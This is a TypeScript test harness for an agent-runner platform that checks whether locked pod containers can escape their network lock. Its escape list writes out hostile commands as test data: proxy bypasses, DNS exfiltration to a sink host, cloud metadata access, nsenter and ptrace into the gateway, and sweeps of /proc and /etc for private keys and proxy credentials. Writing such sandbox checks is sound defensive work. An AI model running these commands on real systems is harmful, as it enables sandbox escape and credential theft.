/**
 * One gate case as the worker would start it: the grant compiled from the plugin's own `podAccess`, and the pod's env
 * taken from the real Job spec, so the gate cannot drift from a run pod (ADR 0107).
 */
import { randomUUID } from 'node:crypto';
import { mkdir, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import type { AgentPackage } from '../../packages/plugin-sdk/src/agent';
import type { AgentCredentialType } from '../../packages/plugin-sdk/src/agent';
import type { ProviderPackage, PluginDeps } from '../../packages/plugin-sdk/src/plugins';
import { parsePodAccess } from '../../packages/core/src/providers/host';
import { alwaysReachable, lockedContainers, networkPolicyOf } from '../../packages/core/src/runners/network-policy';
import type { AlwaysReachable } from '../../packages/core/src/gateway/policy';
import { createRunCa } from '../../packages/core/src/broker/ca';
import {
  compileGrant,
  grantHosts,
  grantSecretName,
  hashProxyKey,
  newCollectKey,
  newPlaceholder,
  newProxyKey,
  type CompiledGrant,
  type Grant,
  type GrantPartKey,
  type GrantSubject,
} from '../../packages/core/src/broker/grant';
import { FileGrantBackend, GrantWriter } from '../../packages/core/src/broker/grant-store';
import {
  BROKER_CA_KEY,
  BROKER_CA_PATH,
  BROKER_PROXY_URL_KEY,
  REPO_URL_KEY,
  SETUP_CONTAINER,
  WORKSPACE_TOKEN_KEY,
  buildRunJob,
  buildSetupTestJob,
  type RunJobInput,
} from '../../packages/core/src/kube/job-spec';
import { REFUSAL_PROBE } from '../../packages/plugin-sdk/src/testkit/broker-gate';
import type {
  AgentGateCase,
  EmptyGateCase,
  GateCase,
  GateCommand,
  GateGitRepo,
} from '../../packages/plugin-sdk/src/testkit/broker-gate';
import { FETCH_TOOLS_CONTAINER, GATEWAY_CONTAINER } from '../../packages/core/src/kube/gateway';
import { ALLOWED_HOST, SINK_ADDRESS } from './hosts';
import type { NetworkLevel, RunnerNetworkAccess, RunnerNetworkProfiles } from '../../packages/contracts/src';
import { BLOCKED_HOST, UNTRUSTED_MARK, type GateContainer } from './check';

/** The repository the gate adds for a board case's pod to clone: public, on no plugin's host. */
export const GATE_REPO: GateGitRepo = {
  host: 'code.gate.test',
  path: 'gate/board',
  credentialKey: null,
  username: 'gate',
};

const AUTHORIZED_BY = 'gate-user';

/** The fake hosts are on loopback, which the pod proxy refuses unless it is opened, as for the broker. */
const ALLOW_CIDRS = ['127.0.0.0/8', '::1/128'];

/** Longest one command may run, and the whole setup script. */
const COMMAND_SECONDS = 60;
const SETUP_SECONDS = 600;

export interface BuiltCase {
  id: string;
  /**
   * `setup` runs a setup-test Job; an agent case is a run Job that starts, then one that resumes; `none` runs no pod.
   * `shell-start` and `shell-resume` are a code case's run Jobs: its read command is run in shells of the live session.
   * The `locked` ones have a None or Limited container behind a gateway: a code case's run Job with a setup script, and
   * an agent case's start and resume.
   */
  phase:
    | 'setup'
    | 'start'
    | 'resume'
    | 'none'
    | 'shell-start'
    | 'shell-resume'
    | 'locked'
    | 'locked-start'
    | 'locked-resume';
  /** Relative to the state dir. */
  dir: string;
  /** A code case's run pods, which follow its setup pod. */
  shells?: BuiltCase[];
}

export interface CaseMeta {
  id: string;
  plugin: string;
  caseName: string;
  commands: string[];
  expectedRefusals: { method: string; path: string }[];
  /** An agent case: where each command's proof shows. A setup case prints its own verdicts instead. */
  evidence?: Record<string, { where: 'start' | 'resume' | 'requests' | 'answered'; text: string }>;
  /** A case behind the gateway: its containers that are None or Limited. */
  locked?: readonly GateContainer[];
}

export interface BuildCaseInput {
  plugin: string;
  kind: 'code' | 'board';
  gateCase: GateCase<string>;
  provider: ProviderPackage;
  stateDir: string;
}

const base64 = (text: string): string => Buffer.from(text).toString('base64');

/** The shells of a run pod the smoke script reads in: the agent's own, and one like the attached terminal's. */
const RUN_SHELLS = ['agent_read', 'shell_read'] as const;

/** A setup script that runs each command, bounded, and prints `gate: <name> ok|FAIL`. */
function setupScript(commands: [string, GateCommand][]): string {
  const calls = commands.map(([name, c]) => `gate_run ${name} ${base64(c.run)} ${base64(c.expect)}`);
  return `gate_run() {
  local out
  echo "gate: start $1"
  printf '%s' "$2" | base64 -d > "/tmp/gate-$1.sh"
  out="$(timeout ${COMMAND_SECONDS} bash "/tmp/gate-$1.sh" 2>&1)"
  printf '%s\\n' "$out" | tail -n 20 | sed 's/^/gate-out| /'
  if grep -qF -- "$(printf '%s' "$3" | base64 -d)" <<< "$out"; then echo "gate: $1 ok"; else echo "gate: $1 FAIL"; fi
}
${calls.join('\n')}
`;
}

const deps = (config: Record<string, unknown>): PluginDeps => ({
  config,
  fetch: () => Promise.reject(new Error('the gate gives a plugin no network')),
  now: () => new Date(),
  publicOrigin: 'https://desk.gate.test',
  log: { warn: () => undefined },
});

const POD = {
  cpuRequest: '1',
  cpuLimit: '2',
  memoryRequest: '1Gi',
  memoryLimit: '4Gi',
  ephemeralStorageLimit: '4Gi',
  workspaceSizeLimit: '1Gi',
};

/** The worker writes a collect key when the access declares either kind of reply. */
const collects = (c: CompiledGrant): boolean => c.commentReplies.length + c.changeRequestReplies.length > 0;

/** Compiled access as the worker stores it for one pod: a grant the broker reads, and the pod's proxy and CA. */
async function writeGrant(o: { compiled: CompiledGrant; subject: GrantSubject; stateDir: string }) {
  const orgId = randomUUID();
  const projectId = randomUUID();
  const subjectId = randomUUID();
  const proxyKey = newProxyKey();
  const ca = await createRunCa({ clock: { now: () => new Date() }, validForMs: 3_600_000 });
  const grant: Grant = {
    version: 1,
    orgId,
    projectId,
    subject: o.subject,
    subjectId,
    routes: o.compiled.routes,
    values: o.compiled.values,
    placeholders: o.compiled.placeholders,
    proxyKeySha256: hashProxyKey(proxyKey),
    // As the worker writes it when collecting is on: the broker keeps the ids of the comments the pod creates, and the
    // links of the change requests it opens.
    ...(collects(o.compiled) ? { collectKey: newCollectKey() } : {}),
    ...(o.compiled.commentReplies.length > 0 ? { commentReplies: o.compiled.commentReplies } : {}),
    ...(o.compiled.changeRequestReplies.length > 0 ? { changeRequestReplies: o.compiled.changeRequestReplies } : {}),
    ca,
    createdAt: new Date().toISOString(),
  };
  await new GrantWriter(new FileGrantBackend(join(o.stateDir, 'grants'), 'agentdesk-broker')).write(grant);
  const secret: Record<string, string> = {
    [BROKER_PROXY_URL_KEY]: `http://${grantSecretName(orgId, o.subject, subjectId)}:${proxyKey}@127.0.0.1:3128`,
    [BROKER_CA_KEY]: ca.certPem,
  };
  return { grant, secret, orgId, projectId, subjectId };
}

type Job = ReturnType<typeof buildRunJob>;
type Container = NonNullable<NonNullable<Job['spec']>['template']['spec']>['containers'][number];

/** The init container of that name, which the Job must have. */
function initContainer(job: Job, name: string): Container {
  const found = job.spec?.template.spec?.initContainers?.find((c) => c.name === name);
  if (found === undefined) throw new Error(`the Job has no ${name} container`);
  return found;
}

/** The `-e` pairs of a Job's env, as the kubelet would give them to the container (default: the main one). */
function dockerEnv(job: Job, secret: Record<string, string>, id: string, container?: Container): string[] {
  const args: string[] = [];
  for (const e of (container ?? job.spec?.template.spec?.containers[0])?.env ?? []) {
    const key = e.valueFrom?.secretKeyRef?.key;
    // `$$` is the Job's escape for a literal `$`; the kubelet undoes it, so the gate does too.
    const value = key === undefined ? e.value?.replaceAll('$$', () => '$') : secret[key];
    if (value === undefined) throw new Error(`${id}: the Job reads ${e.name}, which the gate has no value for`);
    args.push('-e', `${e.name}=${value}`);
  }
  return args;
}

/** What the smoke script gives one pod: its env, its workspace token file and its run CA. */
const argsFile = (args: string[]): string => args.map((a) => `${a}\0`).join('');

async function writePod(dir: string, args: string[], secret: Record<string, string>): Promise<void> {
  await mkdir(dir, { recursive: true });
  await writeFile(join(dir, 'args'), argsFile(args));
  await writeFile(join(dir, 'token'), secret[WORKSPACE_TOKEN_KEY] ?? '');
  await writeFile(join(dir, 'ca.crt'), secret[BROKER_CA_KEY] ?? '');
}

/** `grant.json` holds the case's first grant, `grants.json` every one. */
async function writeCase(dir: string, meta: CaseMeta, grants: [Grant, ...Grant[]]): Promise<void> {
  await mkdir(dir, { recursive: true });
  await writeFile(join(dir, 'case.json'), JSON.stringify(meta));
  await writeFile(join(dir, 'grant.json'), JSON.stringify(grants[0]), { mode: 0o600 });
  await writeFile(join(dir, 'grants.json'), JSON.stringify(grants), { mode: 0o600 });
}

/** What a case's pods are built from: the plugin's access, compiled and stored as one grant. */
async function prepareCase(o: BuildCaseInput, id: string) {
  const { gateCase } = o;
  const parts = o.provider.create(deps(gateCase.config));
  const ctx = {
    connectionId: 'gate-connection',
    externalId: 'gate-account',
    config: gateCase.config,
    credential: gateCase.credential,
  };
  const { repoPath, ticketRef, boardPath } = gateCase.run;
  const run = { repoPath, ticketRef, boardPath };
  const workspaceToken = gateCase.credential.workspaceToken ?? gateCase.credential.token ?? '';
  const declared =
    o.kind === 'code'
      ? await parts.code?.podAccess?.(ctx, { run, workspaceToken })
      : await parts.board?.podAccess?.(ctx, { run });
  const access = parsePodAccess(declared);
  if (access === null) throw new Error(`${id}: the plugin declared no pod access`);
  const partKey: GrantPartKey = o.kind;
  const compiled = compileGrant({ parts: [{ partKey, access }], run });

  // The broker reads "created" replies for run grants only, so a case that declares them gets one.
  const subject: GrantSubject = collects(compiled) ? 'run' : 'setup-test';
  const stored = await writeGrant({ compiled, subject, stateDir: o.stateDir });

  const code = o.kind === 'code' ? parts.code : undefined;
  if (o.kind === 'code' && repoPath === null) throw new Error(`${id}: a code case needs a repository`);
  // A code case clones the address the plugin gives a run; a board case clones the gate's own public repository.
  const repoUrl =
    code && repoPath !== null
      ? await code.repoUrl(ctx, { repoPath })
      : `https://${GATE_REPO.host}/${GATE_REPO.path}.git`;
  const first = access.env[0];
  const named = first !== undefined && 'credentialId' in first ? first.credentialId : access.credentials[0]?.id;
  const credential = o.kind === 'code' ? named : undefined;
  const tokenPlaceholder =
    (credential === undefined ? undefined : compiled.placeholders[`${partKey}:${credential}`]) ?? newPlaceholder();
  const secret: Record<string, string> = {
    [REPO_URL_KEY]: repoUrl,
    [WORKSPACE_TOKEN_KEY]: tokenPlaceholder,
    ...stored.secret,
  };
  const broker = {
    placeholderEnv: [...compiled.env, ...compiled.vars],
    hosts: grantHosts(compiled.routes),
    allowCidrs: ALLOW_CIDRS,
  };
  return { access, partKey, run, compiled, stored, code, repoUrl, secret, broker };
}

type Prepared = Awaited<ReturnType<typeof prepareCase>>;
type CodeSide = NonNullable<Prepared['code']>;

/** A code case's run Job. */
function codeRunInput(c: Prepared, code: CodeSide, o: { resume: boolean; setupScript: string | null }): RunJobInput {
  return {
    runId: c.stored.subjectId,
    orgId: c.stored.orgId,
    projectId: c.stored.projectId,
    image: 'runner',
    prompt: 'gate',
    checkoutRef: 'main',
    credentialEnvKeys: [],
    gitUsername: code.gitCredentialUsername(),
    gitHost: new URL(c.repoUrl).host,
    cliTokenEnvName: code.cliTokenEnvName(),
    runnerTools: code.runnerTools ?? [],
    maxTurns: null,
    agentEnv: [],
    deadlineSeconds: SETUP_SECONDS,
    resume: o.resume,
    botName: 'agentdesk',
    botEmail: 'agentdesk@example.test',
    author: { name: AUTHORIZED_BY, email: `${AUTHORIZED_BY}@example.test`, authorizedBy: AUTHORIZED_BY },
    setupTimeoutSeconds: SETUP_SECONDS,
    setupScript: o.setupScript,
    pod: POD,
    broker: c.broker,
  };
}

export async function buildCase(o: BuildCaseInput): Promise<BuiltCase> {
  const { gateCase } = o;
  const id = `${o.plugin}--${gateCase.name}`;
  const dir = join('cases', id);
  const out = join(o.stateDir, dir);
  await mkdir(out, { recursive: true });

  const prepared = await prepareCase(o, id);
  const { stored, code, repoUrl, secret, broker } = prepared;
  const commands: [string, GateCommand][] = [
    ...Object.entries(gateCase.commands),
    ...(gateCase.extra ?? []).map((c, i): [string, GateCommand] => [`extra-${i + 1}`, c]),
  ];
  const job = buildSetupTestJob({
    setupTestId: stored.subjectId,
    orgId: stored.orgId,
    projectId: stored.projectId,
    image: 'runner',
    checkoutRef: 'main',
    script: setupScript(commands),
    setupTimeoutSeconds: SETUP_SECONDS,
    botName: 'agentdesk',
    botEmail: 'agentdesk@example.test',
    gitUsername: code?.gitCredentialUsername() ?? GATE_REPO.username,
    gitHost: new URL(repoUrl).host,
    cliTokenEnvName: code?.cliTokenEnvName() ?? 'GATE_TOKEN',
    pod: POD,
    broker,
  });

  const args = dockerEnv(job, secret, id);

  // A code case's CLI must also sign in from a run pod, on a start and on a resume.
  const read = o.kind === 'code' ? gateCase.commands.issue_read : undefined;
  const meta: CaseMeta = {
    id,
    plugin: o.plugin,
    caseName: gateCase.name,
    commands: [
      ...commands.map(([name]) => name),
      ...(read ? ['start', 'resume'].flatMap((p) => RUN_SHELLS.map((s) => `${p}_${s}`)) : []),
    ],
    expectedRefusals: gateCase.expectedRefusals ?? [],
  };
  // Only the gate hands the pod its collect key, so a command can ask the broker which comment ids it saw.
  if (stored.grant.collectKey !== undefined) args.push('-e', `GATE_COLLECT_KEY=${stored.grant.collectKey}`);
  // Only a run Job installs the plugin's tools; the gate fetched and checked them before the pod, which has no route out.
  const tools = code?.runnerTools ?? [];
  const toolsDir = ['-e', 'AGENTDESK_TOOLS_LOCAL_DIR=/tools'];
  if (tools.length > 0) args.push('-e', `AGENTDESK_RUNNER_TOOLS=${JSON.stringify(tools)}`, ...toolsDir);
  await writePod(out, args, secret);
  await writeCase(out, meta, [stored.grant]);
  if (!code || !read) return { id, phase: 'setup', dir };

  const shells: BuiltCase[] = [];
  for (const phase of PHASES) {
    const runJob = buildRunJob(codeRunInput(prepared, code, { resume: phase === 'resume', setupScript: null }));
    const podDir = join(dir, `shell-${phase}`);
    const podOut = join(o.stateDir, podDir);
    await writePod(podOut, [...dockerEnv(runJob, secret, id), ...(tools.length > 0 ? toolsDir : [])], secret);
    await writeFile(join(podOut, 'read.sh'), `${read.run}\n`);
    await writeFile(join(podOut, 'expect'), read.expect);
    shells.push({ id, phase: `shell-${phase}`, dir: podDir });
  }
  return { id, phase: 'setup', dir, shells };
}

/** Tells the smoke script which gateway folder a locked container mounts; a Full one has no such entry. */
const sharedArgs = (profile: GateContainer | undefined): string[] =>
  profile === undefined ? [] : ['-e', `GATE_SHARED=shared-${profile}`];

/** What the gateway container of a locked pod gets: its env from the Job, and the policy as the worker writes it. */
async function writeGateway(
  dir: string,
  o: {
    job: Job;
    secret: Record<string, string>;
    id: string;
    accesses: Partial<RunnerNetworkProfiles>;
    always: AlwaysReachable[];
  },
): Promise<void> {
  const policy = networkPolicyOf(o.accesses, o.always);
  if (policy === null) throw new Error(`${o.id}: a locked pod has no policy at Full`);
  const env = dockerEnv(o.job, o.secret, o.id, initContainer(o.job, GATEWAY_CONTAINER));
  await writeFile(join(dir, 'gateway-args'), argsFile(env));
  await writeFile(join(dir, 'policy.json'), JSON.stringify(policy));
}

/** What a run that is set up correctly does: ticket, clone, push and pull request (T-20). */
const LOCKED_COMMANDS = new Set([
  'clone',
  'fetch',
  'push',
  'issue_read',
  'issue_comment',
  'change_read',
  'change_create',
  'change_edit',
  'change_comment',
]);

/** A command that ends by asking the broker's health port what it saw; a locked pod cannot reach that port. */
const ASKS_BROKER = / >\/dev\/null && curl [^&|;]*http:\/\/127\.0\.0\.1:3129(\/[a-z-]+)$/;

/** The shells of a locked run pod that read the ticket, named as `read_in_shells` prints them. */
const LOCKED_SHELLS = RUN_SHELLS.map((shell) => `locked_${shell}`);

/** Every attempt of the escape list: its name, and a command that exits 0 only when it got out. */
const ATTEMPTS: [string, string][] = [
  ['proxy-unset', 'env -u HTTP_PROXY -u HTTPS_PROXY -u http_proxy -u https_proxy curl -fsS "$GATE_BLOCKED_URL"'],
  [
    'proxy-changed',
    'HTTPS_PROXY="http://$GATE_SINK:8080" https_proxy="http://$GATE_SINK:8080" curl -fsS "$GATE_BLOCKED_URL"',
  ],
  ['env-empty', 'env -i PATH="$PATH" curl -fsS "$GATE_BLOCKED_URL"'],
  ['public-ipv4', 'curl -fsS --noproxy "*" http://93.184.216.34/'],
  ['public-ipv6', 'curl -fsS --noproxy "*" "http://[2606:2800:220:1:248:1893:25c8:1946]/"'],
  ['tcp-port', 'curl -fsS --noproxy "*" "http://$GATE_SINK:8080/escape"'],
  [
    'udp',
    `node -e 'const s=require("dgram").createSocket("udp4");s.on("message",()=>process.exit(0));s.send("x",5353,process.env.GATE_SINK);setTimeout(()=>process.exit(1),3000)'`,
  ],
  [
    'dns-direct',
    `node -e 'const r=new (require("dns").promises.Resolver)({timeout:2000,tries:1});r.setServers([process.env.GATE_SINK]);r.resolve4("direct.gate.test").then((a)=>process.exit(a.includes("${SINK_ADDRESS}")?0:1),()=>process.exit(1))'`,
  ],
  [
    'dns-name',
    `node -e 'const r=new (require("dns").promises.Resolver)({timeout:2000,tries:1});r.setServers([process.env.GATE_SINK]);r.resolve4("gate-exfil-data.${BLOCKED_HOST}").then((a)=>process.exit(a.includes("${SINK_ADDRESS}")?0:1),()=>process.exit(1))'`,
  ],
  ['metadata', 'curl -fsS --noproxy "*" http://169.254.169.254/latest/meta-data/'],
  ['private-address', 'curl -fsS "http://$GATE_SINK/" || curl -fsS --noproxy "*" "http://$GATE_SINK/"'],
  [
    'broker-proxy-port',
    'curl -fsS --noproxy "" -x http://127.0.0.1:3128 "$GATE_BLOCKED_URL" || curl -fsS --noproxy "" -x "http://$GATE_SINK:3128" "$GATE_BLOCKED_URL"',
  ],
  [
    'broker-health-port',
    'curl -fsS --noproxy "*" -H "Authorization: Bearer $GATE_COLLECT_KEY" http://127.0.0.1:3129/comment-ids || curl -fsS --noproxy "*" "http://$GATE_SINK:3129/healthz"',
  ],
  ['unshare', 'unshare -Urn curl -fsS --noproxy "*" "http://$GATE_SINK:8080/escape"'],
  // `[g]ateway`: the pattern must not find the shell that looks for it.
  [
    'nsenter-gateway',
    'for p in /proc/[0-9]*; do grep -qa "[g]ateway.mjs" "$p/cmdline" && nsenter -t "${p#/proc/}" -U -n --preserve-credentials curl -fsS --noproxy "*" "http://$GATE_SINK:8080/escape" && exit 0; done; exit 1',
  ],
  [
    'ptrace-gateway',
    'for p in /proc/[0-9]*; do grep -qa "[g]ateway.mjs" "$p/cmdline" && perl -e "$GATE_PTRACE" "${p#/proc/}" && exit 0; done; exit 1',
  ],
  // Signal 0 asks only whether a signal could be sent.
  [
    'kill-gateway',
    'for p in /proc/[0-9]*; do grep -qa "[g]ateway.mjs" "$p/cmdline" && kill -0 "${p#/proc/}" && exit 0; done; exit 1',
  ],
  ['ptrace-attached', 'perl -e "$GATE_PTRACE" "$GATE_ATTACHED"'],
  [
    'secrets',
    '{ env; cat /proc/[0-9]*/environ | tr "\\0" "\\n"; grep -rsh -D skip . /run /etc; } 2>/dev/null | grep -qE "BEGIN [A-Z ]*PRIVATE KEY|org-[0-9a-f-]+-grant-[0-9a-z-]+:[^@]+@|\\"always\\":\\["',
  ],
  [
    'replace-socket',
    'cd /run/agentdesk-gateway && { rm -f proxy.sock || mv proxy.sock old.sock || ln -sfn /tmp/x proxy.sock; }',
  ],
  ['host-header', 'curl -fsS -H "Host: $GATE_BLOCKED_HOST" "$GATE_CONTROL_URL"'],
  ['tls-name', 'curl -fsS --connect-to "$GATE_BLOCKED_HOST:443:$GATE_ALLOWED_HOST:443" "$GATE_BLOCKED_URL"'],
];

/** What the setup script of a locked code case leaves on the workspace for the attempts below, and its process. */
const LEFT_STARTED = 'gate-bg-started';
const LEFT_PROXY = 'gate-setup-proxy';
const LEFT_SENT = 'gate-bg-sent';
const LEFT_PROCESS = 'gate-leftover';

/**
 * The attempts on the other profile, tried after setup: in the agent's shell and in the attached terminal, when the
 * setup script left its mark. The proxy key is there only after a Full setup.
 */
const OTHER_PROFILE: [string, string][] = [
  // Setup's socket, volume or the policy file in sight.
  [
    'setup-socket',
    '[ -e /etc/agentdesk-gateway ] || [ -e /run/agentdesk-gateway/setup ] || [ -n "$(find /run /tmp -name proxy.sock ! -path /run/agentdesk-gateway/proxy.sock 2>/dev/null)" ] || grep -qE "shared-setup|gateway-config" /proc/self/mountinfo',
  ],
  // To the broker directly, and through this room's own gateway. `-k`: the broker tunnels an undeclared site as it is,
  // and this pod does not trust that site's certificate.
  [
    'setup-proxy-key',
    `p="$(cat "$GATE_LEFT_DIR/${LEFT_PROXY}")"; [ -n "$p" ] || exit 0; c="\${p#*://}"; c="\${c%%@*}"; for to in 127.0.0.1:3128 "$GATE_SINK:3128" 127.0.0.1:3130; do curl -fsS -k --noproxy "" -x "http://$c@$to" "$GATE_BLOCKED_URL" && exit 0; done; exit 1`,
  ],
  // `[g]`: the pattern must not find the shell that looks for it.
  [
    'setup-process',
    `for p in /proc/[0-9]*; do grep -qa "[g]${LEFT_PROCESS.slice(1)}" "$p/cmdline" && exit 0; done; [ -e "$GATE_LEFT_DIR/${LEFT_SENT}" ]`,
  ],
];

export const ESCAPE_ATTEMPTS: readonly string[] = ATTEMPTS.map(([name]) => name);
export const OTHER_PROFILE_ATTEMPTS: readonly string[] = OTHER_PROFILE.map(([name]) => name);
/** Only an attached terminal has a tmux client to take the place of. */
const DETACH_ATTEMPT = 'tmux-detach-client';
/** The places of the agent container: its own shell and the attached terminal. */
const AGENT_PLACES = ['agent', 'terminal'] as const;

const quoted = (text: string): string => `'${text.replaceAll("'", () => `'\\''`)}'`;

/**
 * The escape list (ADR 0107), `/gate/escape.sh setup|agent|terminal` in the locked containers of a case's pods. An attempt passes only
 * when it fails and the allowed call answers before and after it, so a dead network cannot pass. A person checking a
 * real cluster runs the same script (docs/runbooks/network-access-cluster-check.md).
 */
export const ESCAPE_SCRIPT = `#!/bin/bash
# escape.sh setup|agent|terminal. Env: GATE_SINK, the address of a server only a way round the lock can reach
# (HTTP on 80 and 8080, DNS on UDP 53, a UDP echo on 5353). Defaults: the gate's own allowed and blocked sites.
where="$1"
: "\${GATE_SINK:?}"
export GATE_SINK
export GATE_ALLOWED_HOST="\${GATE_ALLOWED_HOST:-${ALLOWED_HOST}}"
export GATE_BLOCKED_HOST="\${GATE_BLOCKED_HOST:-${BLOCKED_HOST}}"
export GATE_CONTROL_URL="\${GATE_CONTROL_URL:-https://$GATE_ALLOWED_HOST/control}"
export GATE_BLOCKED_URL="https://$GATE_BLOCKED_HOST/"
export GATE_LEFT_DIR="\${GATE_LEFT_DIR:-/workspace}"
# PTRACE_ATTACH of the process given; its syscall number differs by machine.
case "$(uname -m)" in aarch64 | arm64) nr=117 ;; *) nr=101 ;; esac
export GATE_PTRACE="exit(syscall($nr, 16, \\$ARGV[0] + 0, 0, 0) == 0 ? 0 : 1)"
# A process that attached to the pod from outside the room: \`exec -a gate-attached sleep\`.
GATE_ATTACHED=''
for p in /proc/[0-9]*; do
  if grep -qa '[g]ate-attached' "$p/cmdline" 2> /dev/null; then GATE_ATTACHED="\${p#/proc/}"; fi
done
export GATE_ATTACHED

control() { timeout 20 curl -fsS -o /dev/null "$GATE_CONTROL_URL" > /dev/null 2>&1; }
say() { echo "gate: escape_\${where}_$1 $2"; }

attempt() {
  if ! control; then say "$1" 'FAIL control before'; return; fi
  if [ "$1" = ptrace-attached ] && [ -z "$GATE_ATTACHED" ]; then say "$1" 'FAIL no attached process'; return; fi
  if timeout -k 1 5 bash -c "$2" > /dev/null 2>&1; then say "$1" 'FAIL got out'; return; fi
  if ! control; then say "$1" 'FAIL control after'; return; fi
  say "$1" ok
}

${ATTEMPTS.map(([name, command]) => `attempt ${name} ${quoted(command)}`).join('\n')}

if [ "$where" != setup ] && [ -e "$GATE_LEFT_DIR/${LEFT_STARTED}" ]; then
${OTHER_PROFILE.map(([name, command]) => {
  const line = `attempt ${name} ${quoted(command)}`;
  return name === 'setup-proxy-key' ? `  if [ -e "$GATE_LEFT_DIR/${LEFT_PROXY}" ]; then ${line}; fi` : `  ${line}`;
}).join('\n')}
fi

# Last: it replaces the terminal's tmux client with a command of its own.
if [ "$where" = terminal ]; then
  rm -f /tmp/gate-detach-ran /tmp/gate-detach-out
  if ! control; then
    say ${DETACH_ATTEMPT} 'FAIL control before'
  else
    tmux detach-client -E "curl -fsS -o /dev/null $GATE_BLOCKED_URL && : > /tmp/gate-detach-out; : > /tmp/gate-detach-ran"
    for _ in $(seq 1 50); do [ -e /tmp/gate-detach-ran ] && break; sleep 0.1; done
    if [ ! -e /tmp/gate-detach-ran ]; then say ${DETACH_ATTEMPT} 'FAIL did not run'
    elif [ -e /tmp/gate-detach-out ]; then say ${DETACH_ATTEMPT} 'FAIL got out'
    elif ! control; then say ${DETACH_ATTEMPT} 'FAIL control after'
    else say ${DETACH_ATTEMPT} ok; fi
  fi
fi
`;

/** The tools of a run through the gateway (T-19, BR-24, BR-28); `download` is a pinned tool's own address. */
function toolChecks(download: string | null): [string, string][] {
  const control = `https://${ALLOWED_HOST}/control`;
  const redirect = `https://${ALLOWED_HOST}/redirect`;
  return [
    ['tool_curl', `curl -fsS ${control} | grep -q gate-allowed`],
    [
      'tool_node',
      `node -e 'fetch("${control}").then((r)=>r.text()).then((t)=>process.exit(t.includes("gate-allowed")?0:1),()=>process.exit(1))'`,
    ],
    ['tool_npm', `test "$(npm view gate-pkg version --registry=https://${ALLOWED_HOST}/npm/)" = 1.0.0`],
    ['tool_untrusted_ca', `! curl -fsS --cacert /gate/other-ca.pem "${control}?${UNTRUSTED_MARK}"`],
    [
      'tool_redirect',
      `test "$(curl -sS -o /dev/null -w '%{http_code}' ${redirect})" = 302 && ! curl -fsSL ${redirect}`,
    ],
    ...(download === null
      ? []
      : [
          [
            'tool_download_blocked',
            `test "$(curl -sS ${quoted(download)})" = "Network access blocked: ${new URL(download).hostname}"`,
          ] as [string, string],
        ]),
  ];
}

const toolScript = (checks: [string, string][]): string =>
  checks
    .map(
      ([name, command]) =>
        `if bash -c ${quoted(command)} > /dev/null 2>&1; then echo "gate: ${name} ok"; else echo "gate: ${name} FAIL"; fi\n`,
    )
    .join('');

/**
 * A call with the CA file at `BROKER_CA_PATH` as the only authority, in the container `$1`: the broker's run CA in a
 * Full one, the gateway's in a locked one, on the run volume both share.
 */
const CA_SCRIPT = `if GIT_SSL_CAINFO=${BROKER_CA_PATH} git -C /workspace/repo ls-remote origin HEAD 2> /dev/null | grep -q HEAD; then
  echo "gate: ca_$1 ok"
else
  echo "gate: ca_$1 FAIL"
fi
`;

/** The end of a setup script: a process that would call out later, and after a Full setup its proxy key. */
function leaveScript(fullSetup: boolean): string {
  const workspace = '/workspace';
  const key = `cat /proc/[0-9]*/environ 2> /dev/null | tr '\\0' '\\n' | grep -m1 -E '^HTTPS_PROXY=http://[^@/]+@' | cut -d= -f2- > ${workspace}/${LEFT_PROXY}
`;
  return `: > ${workspace}/${LEFT_STARTED}
${fullSetup ? key : ''}setsid bash -c 'sleep 15; : > ${workspace}/${LEFT_SENT}; curl -fsS --noproxy "*" "http://$GATE_SINK:8080/setup-background"' ${LEFT_PROCESS} > /dev/null 2>&1 < /dev/null &
`;
}

/** A profile as a runner would hold it at `level`; at Limited, Setup also gets the package managers. */
const accessAt = (profile: GateContainer, level: NetworkLevel): RunnerNetworkAccess => ({
  level,
  // The allowed site is a rule at Limited, and stands for a Gateway secret's at None.
  allowedRules: level === 'limited' ? [ALLOWED_HOST] : [],
  allowPackageManagers: level === 'limited' && profile === 'setup',
});

/**
 * A code case behind the gateway: the run Job of a runner with these two levels, at least one None or Limited, with the
 * gate's commands as its setup script, so they run in `setup`, and its session in `agent`.
 */
export async function buildLockedCase(
  o: BuildCaseInput & { levels: { setup: NetworkLevel; agent: NetworkLevel } },
): Promise<BuiltCase> {
  const { gateCase, levels } = o;
  const id = `${o.plugin}--${gateCase.name}--${levels.setup}-${levels.agent}`;
  const dir = join('cases', id);
  const out = join(o.stateDir, dir);
  await mkdir(out, { recursive: true });
  const prepared = await prepareCase(o, id);
  const { code, access, partKey, run, stored, secret } = prepared;
  if (!code) throw new Error(`${id}: only a code case is locked`);
  const accesses: RunnerNetworkProfiles = {
    setup: accessAt('setup', levels.setup),
    agent: accessAt('agent', levels.agent),
  };
  const profiles = lockedContainers({ setup: 'setup', agent: 'agent' }, accesses);
  if (profiles === null) throw new Error(`${id}: one of the two levels must lock`);
  const held = (['setup', 'agent'] as const).filter((container) => profiles[container]);

  const outside: string[] = [];
  const commands = Object.entries(gateCase.commands)
    .filter(([name]) => LOCKED_COMMANDS.has(name))
    .map(([name, c]): [string, GateCommand] => {
      const asks = ASKS_BROKER.exec(c.run);
      if (asks === null) return [name, c];
      outside.push(`${name}_id\t${asks[1]}\t${c.expect}\n`);
      return [name, { run: c.run.replace(ASKS_BROKER, ' >/dev/null && echo gate-posted'), expect: 'gate-posted' }];
    });
  // Only a None setup has no rule for the download site. The tool checks are the gateway's: a Full setup runs none.
  const download = levels.setup === 'none' ? (code.runnerTools?.[0]?.artifacts[0]?.url ?? null) : null;
  const tools = profiles.setup ? toolChecks(download) : [];
  const lockedSetup = profiles.setup ? 'bash /gate/tools.sh\nbash /gate/escape.sh setup\n' : '';
  const job = buildRunJob({
    ...codeRunInput(prepared, code, {
      resume: false,
      setupScript: `${setupScript(commands)}bash /gate/ca.sh setup\n${lockedSetup}bash /gate/leave.sh\n`,
    }),
    locked: { allowCidrs: ALLOW_CIDRS.join(','), profiles },
  });

  const collect = stored.grant.collectKey === undefined ? [] : ['-e', `GATE_COLLECT_KEY=${stored.grant.collectKey}`];
  // A Full container installs or finds the tools itself, from the files the script fetched.
  const installs = (code.runnerTools ?? []).length > 0;
  const own = (profile: GateContainer | undefined): string[] => [
    ...sharedArgs(profile),
    ...(profile === undefined && installs ? ['-e', 'AGENTDESK_TOOLS_LOCAL_DIR=/tools'] : []),
  ];
  await writePod(out, [...dockerEnv(job, secret, id), ...collect, ...own(profiles.agent)], secret);
  const setup = dockerEnv(job, secret, id, initContainer(job, SETUP_CONTAINER));
  await writeFile(join(out, 'setup-args'), argsFile([...setup, ...collect, ...own(profiles.setup)]));
